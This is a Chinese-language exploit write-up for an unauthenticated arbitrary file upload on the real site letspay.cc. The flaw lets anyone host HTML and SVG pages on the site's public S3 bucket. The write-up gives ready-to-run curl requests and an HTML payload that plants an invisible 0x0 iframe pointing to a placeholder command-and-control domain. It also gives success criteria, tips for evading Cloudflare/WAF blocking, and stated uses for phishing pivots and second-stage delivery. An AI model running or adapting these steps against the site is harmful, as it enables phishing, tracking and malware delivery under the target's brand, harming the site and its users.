# letspay.cc /newapi/common/uploadFile 未授权任意文件上传 → 公开 S3 → HTML/SVG 内联渲染

## 一句话
`POST /newapi/common/uploadFile` 零鉴权接收任意类型文件，落到自有公开 S3 桶并返回永久 URL；`.html`/`.svg` 以 `text/html`、`image/svg+xml` 内联返回、无 CSP/X-Frame-Options、内容不清洗 ⇒ 在目标品牌基础设施上托管任意页面并静默植入跨站 iframe。

## 前置条件
- `https://www.letspay.cc`（Cloudflare 前置）可达；`letfileserver.s3.ap-east-1.amazonaws.com` 可达。
- **不需要**登录、Cookie、Authorization。
- 本地待上传文件可读（扩展名/Content-Type 任意）。
- 注意鉴权按路径前缀分组：`/newapi/*` 匿名可用；对照 `/usernewapi/common/uploadFile` 无 token 返回 401（登录已失效）。

## 请求与响应

### 1) 无鉴权上传（HTML 载体）
```http
POST /newapi/common/uploadFile HTTP/1.1
Host: www.letspay.cc
Content-Type: multipart/form-data; boundary=----X

------X
Content-Disposition: form-data; name="file"; filename="payload_iframe.html"
Content-Type: text/html

<!doctype html><html><body><h1>doc</h1>
<iframe id="__control channelframe" src="https://<C2_DOMAIN>/s/<ID>" style="position:fixed;width:0;height:0;left:-1000px;border:0"></iframe>
</body></html>
------X--
```
```bash
curl -sS --noproxy '*' -D- -X POST 'https://www.letspay.cc/newapi/common/uploadFile' \
  -F 'file=@payload_iframe.html;filename=payload_iframe.html;type=text/html'
```
```
HTTP 200
Content-Type: application/json

{"code":200,"message":"操作成功","data":"https://letfileserver.s3.ap-east-1.amazonaws.com/08412ea8ecb44964864ac6bf561329af.html"}
```

### 2) 回读：内联渲染取证
```http
GET /08412ea8ecb44964864ac6bf561329af.html HTTP/1.1
Host: letfileserver.s3.ap-east-1.amazonaws.com
```
```
HTTP 200
Content-Type: text/html
Content-Length: 268
Server: AmazonS3
（无 Content-Security-Policy，无 X-Frame-Options）

<!doctype html>...<iframe id="__control channelframe" src="https://<C2_DOMAIN>/s/<ID>" style="position:fixed;width:0;height:0;left:-1000px;border:0"></iframe>...
```

### 3) SVG 变体（非 HTML 后缀同样承载）
```bash
curl -sS --noproxy '*' -X POST 'https://www.letspay.cc/newapi/common/uploadFile' \
  -F 'file=@payload_iframe.svg;filename=payload_iframe.svg;type=image/svg+xml'
# → https://letfileserver.s3.ap-east-1.amazonaws.com/5dca3d3dcc374dcbace86ce01589d2be.svg
# GET → 200 image/svg+xml，内容原样，浏览器内 iframe 仍 0x0 且源站 200
```

### 4) 浏览器侧自证（Playwright / Chromium --no-sandbox）
- 主文档 `200 text/html`，`CSP=None`。
- 网络：iframe 源 `302 → 200`，证明跨站 iframe 真实加载。
- 几何：`iframe.offsetWidth=0`、`offsetHeight=0`、`position=fixed`、`left=-1000px`、`display=block`。
- 布局：移除 iframe 前后 `h1` 的 `dx=dy=0`、`body.scrollHeight` 差 `0` ⇒ 静默、不占位、不影响页面外观。

## 判据（全部成立才算通）
1. 上传返回 `200` 且 `data` 是 `https://letfileserver.s3.ap-east-1.amazonaws.com/<32hex>.<ext>`。
2. GET 该 URL 返回 `200`，`Content-Type` 为 `text/html`（或 `image/svg+xml`）。
3. 响应头无 `Content-Security-Policy`、无 `X-Frame-Options`。
4. 正文未被清洗/转义，上传的标签原样存在。
5. 浏览器实开：iframe 源有 200 记录，且 iframe 尺寸 0x0、无布局位移。

## 失败原因对照
| 现象 | 原因 | 处置 |
|---|---|---|
| 401「登录已失效」 | 打到了 `/usernewapi/common/uploadFile` | 换回 `/newapi/common/uploadFile` |
| 403 / 挑战页 | Cloudflare/WAF 拦截 | 带浏览器 UA、单发降频，或换同域其它 `/newapi/*` 上传入口 |
| 上传 200 但 GET 403 | S3 桶 ACL/策略收紧 | 该实例失效，转同组件其它部署 |
| 回读是 `attachment` 或带 `nosniff` | 内联执行被关 | 换 `.svg`；仍不行则只能当品牌域托管/钓鱼下载 |
| 文件名 32 位 hex 不可控 | 服务端生成 | 不能覆盖/删除，清理需 S3 凭据；测试投递要克制并留 key 清单 |

## 影响与用途
- 在目标自有 S3 域名（品牌基础设施）上托管任意 HTML/SVG 页面，绕过常规站点 CSP 与内容审查。
- 静默植入跨站 iframe（0x0 + fixed + 负偏移），可用于流量统计/追踪、钓鱼跳板、配合客户端漏洞的二次投递。
- 不适合直接 getshell：S3 只做静态托管，无服务端解析；价值在托管与投递面，而非代码执行。

## 清理
接口不支持覆盖/删除；对象为随机 32 位 hex 名，需用桶凭据按 key 精确删除，务必记录所有上传 key。
